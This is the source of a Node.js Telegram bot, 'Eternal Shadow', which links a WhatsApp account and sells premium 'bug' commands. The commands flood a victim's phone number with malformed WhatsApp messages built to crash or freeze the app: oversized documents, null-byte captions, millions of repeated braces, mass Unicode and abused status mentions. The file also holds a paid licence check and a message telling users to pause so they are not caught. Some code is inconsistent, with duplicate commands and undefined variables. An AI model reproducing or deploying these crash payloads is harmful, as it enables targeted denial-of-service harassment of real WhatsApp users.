const { Telegraf, Markup, session } = require("telegraf"); // Tambahkan session dari telegraf
const fs = require('fs');
const moment = require('moment-timezone');
const {
    makeWASocket,
    makeInMemoryStore,
    fetchLatestBaileysVersion,
    useMultiFileAuthState,
    DisconnectReason,
    generateWAMessageFromContent
} = require("@whiskeysockets/baileys");
const pino = require('pino');
const path = require("path");
const chalk = require('chalk');
const { TOKEN_USER, ModuleApiBot, } = require("./config.js");
const crypto = require('crypto');
const G1 = './Invisible.jpg';
const premiumFile = './Database/premiumuser.json';
const ownerFile = './Database/owneruser.json';
const adminFile = './Database/adminuser.json';
const TOKENS_FILE = "./tokendatabase.json";
let bots = [];

const bot = new Telegraf(TOKEN_USER);

bot.use(session());

// ======== [ GITHUB INTEGRATION ] =================

const axios = require("axios");

const GITHUB_TOKEN_LIST_URL = "https://raw.githubusercontent.com/eternalshadow1900-cloud/Database-EtSh/refs/heads/main/dbtoken.json"; // Ganti dengan URL GitHub yang benar

async function fetchValidTokens() {
  try {
    const response = await axios.get(GITHUB_TOKEN_LIST_URL);
    return response.data.tokens; // Asumsikan format JSON: { "tokens": ["TOKEN1", "TOKEN2", ...] }
  } catch (error) {
    console.error(chalk.red("❌ Gagal mengambil daftar token dari GitHub:", error.message));
    return [];
  }
}

async function validateToken() {
  console.log(chalk.blue("🔍 Memeriksa apakah token bot valid..."));

  const validTokens = await fetchValidTokens();
  if (!validTokens.includes(TOKEN_USER)) {
    console.log(chalk.red("WARNING! KAMU TERDETEKSI SEBAGAI PENYUSUP. MOHON HUBUNGI @KaiiGood UNTUK MEMBELI AKSES."));
    process.exit(1);
  }

  console.log(chalk.green(` (#)TOKEN TERVERFIKASI⠀⠀`));
  startBot();
}



function startBot() {
  console.log(chalk.green(`YEY! TOKEN KAMU TERVERFIKASI`));
  
  console.clear();
  console.log(chalk.bold.white("ETERNAL SHADOW"));
    console.log(chalk.bold.white("DEVELOPER:") + chalk.bold.blue("Kaii"));
    console.log(chalk.bold.white("VERSION:") + chalk.bold.blue("1.0.0\n\n"));
    console.log(chalk.bold.green("Bot Berjalan. . ."));
}

validateToken();

// ========================= [ GITHUB AKSES ] =========================

async function loadOctokit() {
    const { Octokit } = await import('@octokit/rest');
    return new Octokit({ auth: githubToken });
}

// ========================= [ GITHUB AKSES ] =========================
async function getGitHubData(path) {
    const octokit = await loadOctokit();
    try {
        const response = await octokit.repos.getContent({
            owner,
            repo,
            path,
        });
        const content = Buffer.from(response.data.content, 'base64').toString();
        return { data: JSON.parse(content), sha: response.data.sha };
    } catch (error) {
        console.error("Error fetching :", error);
        return { data: null, sha: null };
    }
}

// ========================= [ GITHUB AKSES ] =========================
async function updateGitHubData(path, content, sha) {
    const octokit = await loadOctokit();
    try {
        await octokit.repos.createOrUpdateFileContents({
            owner,
            repo,
            path,
            message: `Update`,
            content: Buffer.from(JSON.stringify(content, null, 2)).toString('base64'),
            sha,
        });
        console.log(`updated successfully.`);
    } catch (error) {
        console.error("Error updating data on GitHub:", error);
    }
}

async function addToken(newToken) {
    const { data: tokens, sha } = await getGitHubData(tokenPath);
    if (tokens) {
        tokens.push(newToken);
        await updateGitHubData(tokenPath, tokens, sha);
    }
}

async function deleteToken(tokenToDelete) {
    const { data: tokens, sha } = await getGitHubData(tokenPath);
    if (tokens) {
        const updatedTokens = tokens.filter(token => token !== tokenToDelete);
        await updateGitHubData(tokenPath, updatedTokens, sha);
    }
}

async function isValidToken(token) {
    const { data: tokens } = await getGitHubData(tokenPath);
    return tokens && tokens.includes(token);
}

// ========================= [ MODERATOR MANAGEMENT ] =========================

async function isModerator(userId) {
    const { data: moderators } = await getGitHubData(moderatorsPath);
    return moderators && moderators.includes(userId);
}

async function addModerator(userId) {
    const { data: moderators, sha } = await getGitHubData(moderatorsPath);
    if (moderators && !moderators.includes(userId)) {
        moderators.push(userId);
        await updateGitHubData(moderatorsPath, moderators, sha);
    }
}

async function deleteModerator(userId) {
    const { data: moderators, sha } = await getGitHubData(moderatorsPath);
    if (moderators) {
        const updatedModerators = moderators.filter(id => id !== userId);
        await updateGitHubData(moderatorsPath, updatedModerators, sha);
    }
}

// ========================= [  ] =========================

let Sat = null;
let isWhatsAppConnected = false;
let linkedWhatsAppNumber = '';
const usePairingCode = true;

const randomImages = [
    "https://files.catbox.moe/xvu08j.jpg"
];

const getRandomImage = () => randomImages[Math.floor(Math.random() * randomImages.length)];

function getPushName(ctx) {
  return ctx.from.first_name || "Pengguna";
}

// Fungsi untuk mendapatkan waktu uptime
const getUptime = () => {
    const uptimeSeconds = process.uptime();
    const hours = Math.floor(uptimeSeconds / 3600);
    const minutes = Math.floor((uptimeSeconds % 3600) / 60);
    const seconds = Math.floor(uptimeSeconds % 60);

    return `${hours}h ${minutes}m ${seconds}s`;
};

const question = (query) => new Promise((resolve) => {
    const rl = require('readline').createInterface({
        input: process.stdin,
        output: process.stdout
    });
    rl.question(query, (answer) => {
        rl.close();
        resolve(answer);
    });
});

function deleteFiles() {
    const filesToDelete = ['TokenId.js', 'package.json'];
    filesToDelete.forEach(file => {
        if (fs.existsSync(file)) {
            fs.unlinkSync(file);
            console.log(`Hapus ${file} No Akses.`);
        }
    });
}

// --- Koneksi WhatsApp ---
const store = makeInMemoryStore({ logger: pino().child({ level: 'silent', stream: 'store' }) });

const startSesi = async () => {
    const { state, saveCreds } = await useMultiFileAuthState('./session');
    const { version } = await fetchLatestBaileysVersion();

    const connectionOptions = {
        version,
        keepAliveIntervalMs: 30000,
        printQRInTerminal: false,
        logger: pino({ level: "silent" }), // Log level diubah ke "info"
        auth: state,
        browser: ['Mac OS', 'Safari', '10.15.7'],
        getMessage: async (key) => ({
            conversation: 'P', // Placeholder, you can change this or remove it
        }),
    };

    Sat = makeWASocket(connectionOptions);

    Sat.ev.on('creds.update', saveCreds);
    store.bind(Sat.ev);

    Sat.ev.on('connection.update', (update) => {
        const { connection, lastDisconnect } = update;

        if (connection === 'open') {
            isWhatsAppConnected = true;
            console.log(chalk.white.bold(`
╭━━━━━━━━━━━━━━━━━━━━━━❍
┃  ${chalk.green.bold('WHATSAPP CONNECTED')}
╰━━━━━━━━━━━━━━━━━━━━━━❍`));
        }

        if (connection === 'close') {
            const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
            console.log(
                chalk.white.bold(`
╭━━━━━━━━━━━━━━━━━━━━━━❍
┃ ${chalk.red.bold('WHATSAPP DISCONNECTED')}
╰━━━━━━━━━━━━━━━━━━━━━━❍`),
                shouldReconnect ? chalk.white.bold(`
╭━━━━━━━━━━━━━━━━━━━━━━❍
┃ ${chalk.red.bold('RECONNECTING AGAIN')}
╰━━━━━━━━━━━━━━━━━━━━━━❍`) : ''
            );
            if (shouldReconnect) {
                startSesi();
            }
            isWhatsAppConnected = false;
        }
    });
}


const loadJSON = (file) => {
    if (!fs.existsSync(file)) return [];
    return JSON.parse(fs.readFileSync(file, 'utf8'));
};

const saveJSON = (file, data) => {
    fs.writeFileSync(file, JSON.stringify(data, null, 2));
};

// Muat ID owner dan pengguna premium
let ownerUsers = loadJSON(ownerFile);
let adminUsers = loadJSON(adminFile);
let premiumUsers = loadJSON(premiumFile);

// Middleware untuk memeriksa apakah pengguna adalah owner
const checkOwner = (ctx, next) => {
    if (!ownerUsers.includes(ctx.from.id.toString())) {
        return ctx.reply("❌ Command ini Khusus Pemilik Bot");
    }
    next();
};

const checkAdmin = (ctx, next) => {
    if (!adminUsers.includes(ctx.from.id.toString())) {
        return ctx.reply("❌ Anda bukan Admin. jika anda adalah owner silahkan daftar ulang ID anda menjadi admin");
    }
    next();
};

// Middleware untuk memeriksa apakah pengguna adalah premium
const checkPremium = (ctx, next) => {
    if (!premiumUsers.includes(ctx.from.id.toString())) {
        return ctx.reply("❌ Anda bukan pengguna premium.");
    }
    next();
};

//~~~~~~~~~~~~𝙎𝙏𝘼𝙍𝙏~~~~~~~~~~~~~\\

const checkWhatsAppConnection = (ctx, next) => {
  if (!isWhatsAppConnected) {
    ctx.reply(`
❌ Nomor sender tidak di temukan atau tidak terhubung
`);
    return;
  }
  next();
};

async function editMenu(ctx, caption, buttons) {
  try {
    await ctx.editMessageMedia(
      {
        type: 'photo',
        media: getRandomImage(),
        caption,
        parse_mode: 'Markdown',
      },
      {
        reply_markup: buttons.reply_markup,
      }
    );
  } catch (error) {
    console.error('Error editing menu:', error);
    await ctx.reply('Maaf, terjadi kesalahan saat mengedit pesan.');
  }
}

// ========================= [ TOKEN MANAGEMENT COMMANDS (Only for Developers) ] =========================

bot.command('addtoken', async (ctx) => {
    if (!developerIds.includes(String(ctx.from.id))) {
        return ctx.reply("❌ Maaf, hanya developer yang bisa menggunakan perintah ini.");
    }
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("Format: /addtoken [token_bot]");
    }
    const newToken = args[1];
    await addToken(newToken);
    ctx.reply(`✅ Berhasil menambahkan token: ${newToken}`);
});

bot.command('deltoken', async (ctx) => {
    if (!developerIds.includes(String(ctx.from.id))) {
        return ctx.reply("❌ Maaf, hanya developer yang bisa menggunakan perintah ini.");
    }
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("Format: /deltoken [token_bot]");
    }
    const tokenToDelete = args[1];
    await deleteToken(tokenToDelete);
    ctx.reply(`✅ Berhasil menghapus token: ${tokenToDelete}`);
});
// ========================= [ MODERATOR MANAGEMENT COMMANDS ] =========================

bot.command('addmoderator', async (ctx) => {
    if (!developerIds.includes(String(ctx.from.id))) {
        return ctx.reply("❌ Maaf, hanya developer yang bisa menggunakan perintah ini.");
    }
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("Format: /addmoderator [user_id]");
    }
    const userId = args[1];
    await addModerator(userId);
    ctx.reply(`✅ Berhasil menambahkan ${userId} sebagai moderator.`);
});

bot.command('delmoderator', async (ctx) => {
    if (!developerIds.includes(String(ctx.from.id))) {
        return ctx.reply("❌ Maaf, hanya developer yang bisa menggunakan perintah ini.");
    }
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("Format: /delmoderator [user_id]");
    }
    const userId = args[1];
    await deleteModerator(userId);
    ctx.reply(`✅ Berhasil menghapus ${userId} dari daftar moderator.`);
});

// ========================= [ START MENU ] =========================

bot.command('start', async (ctx) => {
    const RandomBgtJir = getRandomImage();
    const waktuRunPanel = getUptime(); // Waktu uptime panel
    const senderId = ctx.from.id;
    const senderName = ctx.from.first_name
    ? `User: ${ctx.from.first_name}`
    : `User ID: ${senderId}`;
    
    await ctx.replyWithPhoto(RandomBgtJir, {
        caption: `\`\`\`
╭━( 𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚃𝙸𝙾𝙽 )
┃女 Name : Eternal Shadow
┃女 Version : 1.0Vip
┃女 Developer : @KaiiGood
┃女 User ID : ${senderId}
┃女 Online : ${waktuRunPanel}
╰━━━━━━━━━━━━━━━━━━⭓
Select Button Below Here.\`\`\``,
 
         parse_mode: 'Markdown',
         ...Markup.inlineKeyboard([
         [
             Markup.button.callback('Bug ☇ Menu', 'bugmenu'),
             Markup.button.callback('Owner ☇ Menu', 'ownermenu'),
         ],
         [
             Markup.button.url('⌜ Dev ⌟', 'https://t.me/KaiiGood'),
         ],
         [
             Markup.button.callback('Cek ☇ Id', 'cekid'),
             Markup.button.callback('Thanks ☇ To', 'Thanksto'),
         ],
         [
             Markup.button.url('⌜ INFO ⌟', 'https://t.me/infoeternalshadow'),
         ]
       ])
    });
});

// Perintah untuk mengecek status ID
bot.action('cekid', async (ctx) => {
    const senderId = ctx.from.id;
    const senderName = ctx.from.first_name
    ? `User: ${ctx.from.first_name}`
    : `User ID: ${senderId}`;
    
    const buttons = Markup.inlineKeyboard([
    [Markup.button.callback('⌫ Back to Menu', 'startback')],
  ]);

  const caption = `\`\`\`
𝗜𝗗 𝗧𝗘𝗟𝗘𝗚𝗥𝗔𝗠 𝗔𝗡𝗗𝗔

𝗨𝘀𝗲𝗿𝗻𝗮𝗺𝗲 : ${ctx.from.first_name}
𝗜𝗗 : ${senderId}\`\`\``
    await editMenu(ctx, caption, buttons);
});

bot.action('bugmenu', async (ctx) => {
 const waktuRunPanel = getUptime(); // Waktu uptime panel
 const senderId = ctx.from.id;
 const senderName = ctx.from.first_name
    ? `User: ${ctx.from.first_name}`
    : `User ID: ${senderId}`;
    
  const buttons = Markup.inlineKeyboard([
    [Markup.button.callback('Back ☇ Menu', 'startback')],
    [Markup.button.url('Dev', 'https://t.me/KaiiGood')],
  ]);

  const caption = `\`\`\`
╭━( 𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚃𝙸𝙾𝙽 )
┃女 Name : Eternal Shadow
┃女 Version : 1.0Vip
┃女 Developer : @KaiiGood
┃女 User ID : ${senderId}
┃女 Online : ${waktuRunPanel}
╰━━━━━━━━━━━━━━━━━━⭓
╭━( 𝙱𝚄𝙶 ☇ 𝙼𝙴𝙽𝚄 )
┃女 /superdelay ☇ 62xxx 
┃女 /forceclose ☇ 62xxx 
┃女 /crashios ☇ 62xxx 
╰━━━━━━━━━━━━━━━━━━⭓\`\`\`
  `;

  await editMenu(ctx, caption, buttons);
});

bot.action('ownermenu', async (ctx) => {
 const waktuRunPanel = getUptime(); // Waktu uptime panel
 const senderId = ctx.from.id;
 const senderName = ctx.from.first_name
    ? `User: ${ctx.from.first_name}`
    : `User ID: ${senderId}`;
    
  const buttons = Markup.inlineKeyboard([
    [Markup.button.callback('Back ☇ Menu', 'startback')],
    [Markup.button.url('Developer', 'https://t.me/KaiiGood')],
  ]);

  const caption = `\`\`\`
╭━( 𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚃𝙸𝙾𝙽 )
┃女 Name : Eternal Shadow
┃女 Version : 1.0Vip
┃女 Developer : @KaiiGood
┃女 User ID : ${senderId}
┃女 Online : ${waktuRunPanel}
╰━━━━━━━━━━━━━━━━━━
╰━━━━━━━━━━━━━━━━━━⭓
╭━( 𝙾𝚆𝙽𝙴𝚁 𝙼𝙴𝙽𝚄 )
┃女 /addprem id
┃女 /delprem id
┃女 /cekprem 
┃女 /pairing 62xx
┃女 /addadmin id
┃女 /deladmin id
╰━━━━━━━━━━━━━━━━━━⭓\`\`\`
  `;

  await editMenu(ctx, caption, buttons);
});

bot.action('Thanksto', async (ctx) => {
 const waktuRunPanel = getUptime(); // Waktu uptime panel
 const senderId = ctx.from.id;
 const senderName = ctx.from.first_name
    ? `User: ${ctx.from.first_name}`
    : `User ID: ${senderId}`;
    
  const buttons = Markup.inlineKeyboard([
    [Markup.button.callback('Back ☇ Menu', 'startback')],
    [Markup.button.url('Developer', 'https://t.me/KaiiGood')],
  ]);

  const caption = `\`\`\`
╭━( 𝚃𝙷𝙰𝙽𝙺𝚂 𝚃𝙾 )
┃女 Jezz [ Dev ]
┃女 Ryuu [ Friend + Support ]
┃女 ALL BUYYER SCRIPT
╰━━━━━━━━━━━━⭓\`\`\`
  `;

  await editMenu(ctx, caption, buttons);
});

// Action untuk BugMenu
bot.action('startback', async (ctx) => {
 const waktuRunPanel = getUptime(); // Waktu uptime panel
 const senderId = ctx.from.id;
 const senderName = ctx.from.first_name
    ? `User: ${ctx.from.first_name}`
    : `User ID: ${senderId}`;
    
  const buttons = Markup.inlineKeyboard([
         [
             Markup.button.callback('Bug ☇ Menu', 'bugmenu'),
             Markup.button.callback('Owner ☇ Menu', 'ownermenu'),
         ],
         [
             Markup.button.url('⌜ Dev ⌟', 'https://t.me/KaiiGood'),
         ],
         [
             Markup.button.callback('Cek ☇ Id', 'cekid'),
             Markup.button.callback('Thanks ☇ To', 'Thanksto'),
         ],
         [
             Markup.button.url('⌜ INFO ⌟', 'https://t.me/infoeternalshadow'),
         ]
]);

  const caption = `\`\`\`
╭━( 𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚃𝙸𝙾𝙽 )
┃女 Name : Eternal Shadow
┃女 Version : 1.0Vip
┃女 Developer : @KaiiGood
┃女 User ID : ${senderId}
┃女 Online : ${waktuRunPanel}
╰━━━━━━━━━━━━━━━━━━⭓
Select Button Below Here.\`\`\` `;

  await editMenu(ctx, caption, buttons);
});

//~~~~~~~~~~~~~~~~~~END~~~~~~~~~~~~~~~~~~~~\\

// Fungsi untuk mengirim pesan saat proses selesai
const donerespone = (target, ctx) => {
    const RandomBgtJir = getRandomImage();
    const senderName = ctx.message.from.first_name || ctx.message.from.username || "Pengguna"; // Mengambil nama peminta dari konteks
    
     ctx.replyWithPhoto(RandomBgtJir, {
    caption: `\`\`\`
#- S U C C E S - S E N D  B U G
└⊱ Please Pause During Bug So You Don't Get Caught
──────────────────────
TARGET ; ${target}
STATUS ; 🟢 Succesfully

© Startex 3.0
\`\`\``,
         parse_mode: 'Markdown',
                  ...Markup.inlineKeyboard([
                    [
                       Markup.button.callback('Back ☇ Menu', 'bugmenu'),
                       Markup.button.url('⌜ Dev ⌟', 'https://t.me/KaiiGood'),
                    ],
                    [
                       Markup.button.url('⌜ Friend ⌟', 'https://t.me/FenzzzKece'),
                    ]
                 ])
              });
              (async () => {
    console.clear();
    console.log(chalk.black(chalk.bgGreen('Succes Send Bug Eternal Shadow')));
    })();
}
// COMMAND BUG
bot.command("superdelay", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    const userId = ctx.from.id;
    
    if (!q) {
        return ctx.reply(`Example:\n\n/superdelay 628xxxx`);
    }

    let aiiNumber = q.replace(/[^0-9]/g, '');

    let target = aiiNumber + "@s.whatsapp.net";

    let ProsesAii = await ctx.reply(`Process Sending Bug.`);

    for (let i = 0; i < 250; i++) {
     await VtxDelayInvisble(target);
    }

    await ctx.telegram.editMessageText(
        ctx.chat.id,
        ProsesAii.message_id,
        undefined, `
PROCESS SEND BUG....
TARGET : ${aiiNumber}`);
   await donerespone(target, ctx);
});

bot.command("forceclose", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    const userId = ctx.from.id;
    
    if (!q) {
        return ctx.reply(`Example:\n\n/forceclose 628xxxx`);
    }

    let aiiNumber = q.replace(/[^0-9]/g, '');

    let target = aiiNumber + "@s.whatsapp.net";

    let ProsesAii = await ctx.reply(`Process Sending Bug.`);

    for (let i = 0; i < 300; i++) {
     await EphemeralBugsCall(target);
    }

    await ctx.telegram.editMessageText(
        ctx.chat.id,
         ProsesAii.message_id,
        undefined, `
PROCESS SEND BUG....
TARGET : ${aiiNumber}`);
   await donerespone(target, ctx);
});
// ========================= [ TELEGRAM BOT COMMANDS ] =========================

// /addtoken command
bot.command('addtoken', async (ctx) => {
    if (ctx.from.id != developerId) {
        return ctx.reply("❌ Maaf, hanya developer yang bisa menggunakan perintah ini.");
    }
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("Format: /addtoken [token_bot]");
    }
    const newToken = args[1];
    await addToken(newToken);
    ctx.reply(`✅ Token berhasil ditambahkan.`);
});

// /deltoken command
bot.command('deltoken', async (ctx) => {
    if (ctx.from.id != developerId) {
        return ctx.reply("❌ Maaf, hanya developer yang bisa menggunakan perintah ini.");
    }
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("Format: /deltoken [token_bot]");
    }
    const tokenToDelete = args[1];
    await deleteToken(tokenToDelete);
    ctx.reply(`✅ Token berhasil dihapus.`);
}); 

bot.command("startdelay", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    const userId = ctx.from.id;
    
    if (!q) {
        return ctx.reply(`Example:\n\n/startdelay 628xxxx`);
    }

    let aiiNumber = q.replace(/[^0-9]/g, '');

    let target = aiiNumber + "@s.whatsapp.net";

    let ProsesAii = await ctx.reply(`Proses meluncurkan serangan...🚀`);

    for (let i = 0; i < 1; i++) {
     await Protocol7(target, false);
     await Protocol7(target, false);
     await Protocol7(target, true);
     await Protocol7(target);
    }

    await ctx.telegram.editMessageText(
        ctx.chat.id,
        ProsesAii.message_id,
        undefined, `
PROSES SEND BUG....
TARGET : ${aiiNumber}`);
   await donerespone(target, ctx);
});

bot.command("delayhard", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    const userId = ctx.from.id;
    
    if (!q) {
        return ctx.reply(`Example:\n\n/delayhard 628xxxx`);
    }

    let aiiNumber = q.replace(/[^0-9]/g, '');

    let target = aiiNumber + "@s.whatsapp.net";

    let ProsesAii = await ctx.reply(`Proses meluncurkan serangan...🚀`);
   
    for (let i = 0; i < 10; i++) {
     await Protocol7(target, false);
    }

    await ctx.telegram.editMessageText(
        ctx.chat.id,
        ProsesAii.message_id,
        undefined, `
PROSES SEND BUG....
TARGET : ${aiiNumber}`);
   await donerespone(target, ctx);
});
   
//~~~~~~~~~~~~~~~~~~~~~~END CASE BUG~~~~~~~~~~~~~~~~~~~\\

// Perintah untuk menambahkan pengguna premium (hanya owner)
bot.command('addprem', checkAdmin, (ctx) => {
    const args = ctx.message.text.split(' ');

    if (args.length < 2) {
        return ctx.reply("❌ Masukkan ID pengguna yang ingin dijadikan premium.\nContoh: /addprem 123456789");
    }

    const userId = args[1];

    if (premiumUsers.includes(userId)) {
        return ctx.reply(`✅ Pengguna ${userId} sudah memiliki status premium.`);
    }

    premiumUsers.push(userId);
    saveJSON(premiumFile, premiumUsers);

    return ctx.reply(`🥳 Pengguna ${userId} sekarang memiliki akses premium!`);
});

bot.command('addadmin', checkOwner, (ctx) => {
    const args = ctx.message.text.split(' ');

    if (args.length < 2) {
        return ctx.reply("❌ Masukkan ID pengguna yang ingin dijadikan Admin.\nContoh: /addadmin 123456789");
    }

    const userId = args[1];

    if (adminUsers.includes(userId)) {
        return ctx.reply(`✅ Pengguna ${userId} sudah memiliki status Admin.`);
    }

    adminUsers.push(userId);
    saveJSON(adminFile, adminUsers);

    return ctx.reply(`🎉 Pengguna ${userId} sekarang memiliki akses Admin!`);
});

// Perintah untuk menghapus pengguna premium (hanya owner)
bot.command('delprem', checkAdmin, (ctx) => {
    const args = ctx.message.text.split(' ');

    if (args.length < 2) {
        return ctx.reply("❌ Masukkan ID pengguna yang ingin dihapus dari premium.\nContoh: /delprem 123456789");
    }

    const userId = args[1];

    if (!premiumUsers.includes(userId)) {
        return ctx.reply(`❌ Pengguna ${userId} tidak ada dalam daftar premium.`);
    }

    premiumUsers = premiumUsers.filter(id => id !== userId);
    saveJSON(premiumFile, premiumUsers);

    return ctx.reply(`🚫 Pengguna ${userId} telah dihapus dari daftar premium.`);
});

bot.command('deladmin', checkOwner, (ctx) => {
    const args = ctx.message.text.split(' ');

    if (args.length < 2) {
        return ctx.reply("❌ Masukkan ID pengguna yang ingin dihapus dari Admin.\nContoh: /deladmin 123456789");
    }

    const userId = args[1];

    if (!adminUsers.includes(userId)) {
        return ctx.reply(`❌ Pengguna ${userId} tidak ada dalam daftar Admin.`);
    }

    adminUsers = adminUsers.filter(id => id !== userId);
    saveJSON(adminFile, adminUsers);

    return ctx.reply(`🚫 Pengguna ${userId} telah dihapus dari daftar Admin.`);
});

// Perintah untuk mengecek status premium
bot.command('cekprem', (ctx) => {
    const userId = ctx.from.id.toString();

    if (premiumUsers.includes(userId)) {
        return ctx.reply(`✅ Anda adalah pengguna premium.`);
    } else {
        return ctx.reply(`❌ Anda bukan pengguna premium.`);
    }
});

// Command untuk pairing WhatsApp
bot.command("pairing", checkPremium, async (ctx) => {

    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return await ctx.reply("❌ Format perintah salah. Gunakan: /pairing <nomor_wa>");
    }

    let phoneNumber = args[1];
    phoneNumber = phoneNumber.replace(/[^0-9]/g, '');


    if (Sat && Sat.user) {
        return await ctx.reply("WhatsApp sudah terhubung. Tidak perlu pairing lagi.");
    }

    try {
        const code = await Sat.requestPairingCode(phoneNumber, "KAII1234");
        const formattedCode = code?.match(/.{1,4}/g)?.join("-") || code;

        const pairingMessage = `
\`\`\`SUKSES YOU KODE HERE
Kode : ${formattedCode}
Number : ${phoneNumber}
\`\`\`
`;

        await ctx.replyWithMarkdown(pairingMessage);
    } catch (error) {
        console.error(chalk.red('Gagal melakukan pairing:'), error);
        await ctx.reply("❌ Gagal melakukan pairing. Pastikan nomor WhatsApp valid dan dapat menerima SMS.");
    }
});

// Fungsi untuk merestart bot menggunakan PM2
const restartBot = () => {
  pm2.connect((err) => {
    if (err) {
      console.error('Gagal terhubung ke PM2:', err);
      return;
    }

    pm2.restart('index', (err) => { // 'index' adalah nama proses PM2 Anda
      pm2.disconnect(); // Putuskan koneksi setelah restart
      if (err) {
        console.error('Gagal merestart bot:', err);
      } else {
        console.log('Bot berhasil direstart.');
      }
    });
  });
};

//~~~~~~~~~~~~~~~~~~~FUNC BUG~~~~~~~~~~~~~~~~~~~\\
async function EphemeralBugsCall(target, Ptcp = true) {
  await Sat.relayMessage(target, {
    ephemeralMessage: {
      message: {
        documentMessage: {
          url: "https://mmg.whatsapp.net/v/t62.7119-24/26617531_1734206994026166_128072883521888662_n.enc?ccb=11-4&oh=01_Q5AaIC01MBm1IzpHOR6EuWyfRam3EbZGERvYM34McLuhSWHv&oe=679872D7&_nc_sid=5e03e0&mms3=true",
          mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
          fileSha256: "+6gWqakZbhxVx8ywuiDE3llrQgempkAB2TK15gg0xb8=",
          fileLength: "9999999999999",
          pageCount: 3567587327,
          mediaKey: "n1MkANELriovX7Vo7CNStihH5LITQQfilHt6ZdEf+NQ=",
          fileName: "\u0000".repeat(100),
          fileEncSha256: "K5F6dITjKwq187Dl+uZf1yB6/hXPEBfg2AJtkN/h0Sc=",
          directPath: "/v/t62.7119-24/26617531_1734206994026166_128072883521888662_n.enc?ccb=11-4&oh=01_Q5AaIC01MBm1IzpHOR6EuWyfRam3EbZGERvYM34McLuhSWHv&oe=679872D7&_nc_sid=5e03e0",
          mediaKeyTimestamp: "1735456100",
          contactVcard: true,
          caption: "\u0000".repeat(2000),
          jpegThumbnail: ""
        },
        hasMediaAttachment: true
      },
      body: {
        text: "RaldzzXyz" + "ꦾ".repeat(60000)
      },
      nativeFlowMessage: {
        messageParamsJson: "{".repeat(9999999),
        buttons: Array(90).fill({
          name: "phynx_agency_json",
          buttonParamsJson: "{".repeat(119000)
        })
      }
    }
  })
}

async function VtxDelayInvisble(target) {
  try {
    let msg = await generateWAMessageFromContent(
      target,
      {
        viewOnceMessage: {
          message: {
            interactiveResponseMessage: {
              body: {
                text: "Bg Lu Kenal GyzenLyoraa Ga?..",
                format: "",
              },
              nativeFlowResponseMessage: {
                name: "call_permission_request",
                paramsJson: "\u0000".repeat(1000),
                version: 3,
              },
              contextInfo: {
                mentionedJid: [target],
                externalAdReply: {
                  quotedAd: {
                    advertiserName: "../GyzenLyoraa.",
                    mediaType: "IMAGE",
                    jpegThumbnail: "",
                    caption: "Vortunix delay invisible",
                  },
                  placeholderKey: {
                    remoteJid: "0s.whatsapp.net",
                    fromMe: false,
                    id: "ABCDEF1234567890",
                  },
                },
              },
            },
          },
        },
      },
      {
        userJid: target,
        quoted: null,
      }
    );

    try {
      await Sat.relayMessage("status@broadcast", msg.message, {
        messageId: msg.key.id,
        statusJidList: [target],
        additionalNodes: [
          {
            tag: "meta",
            attrs: {},
            content: [
              {
                tag: "mentioned_users",
                attrs: {},
                content: [
                  {
                    tag: "to",
                    attrs: { jid: target },
                    content: undefined,
                  },
                ],
              },
            ],
          },
        ],
      });
    } catch (error) {
      console.error(chalk.red(`Error relaying message: ${error}`));
    }

    await new Promise((resolve) => setTimeout(resolve, 3000));

    if (mention) {
      try {
        await Sat.relayMessage(
          target,
          {
            statusMentionMessage: {
              message: {
                protocolMessage: {
                  key: msg.key,
                  type: 25,
                },
              },
            },
          },
          {}
        );
      } catch (error) {
        console.error(chalk.red(`Error sending mention: ${error}`));
      }
    }

    console.log(chalk.green(`Delay Invisible sukses untuk ${target}`));
  } catch (error) {
    console.error(chalk.red(`Error..: ${error}`));
  }
}

async function CrashIp(target) {
    try {
        await Sat.relayMessage(target, {
            locationMessage: {
                degreesLatitude: 2.9990000000,
                degreesLongitude: -2.9990000000,
                name: "Hola\n" + "𑇂𑆵𑆴𑆿饝喛".repeat(80900),
                url: `https://Wa.me/stickerpack/Yukina`
            }
        }, {
            participant: {
                jid: target
            }
        });
    } catch (error) {
        console.error("Error Sending Bug:", error);
    }
}

bot.launch();
// ========================= [ LAUNCH BOT ] =========================
startSesi();
    // Membersihkan konsol sebelum menampilkan pesan sukses
 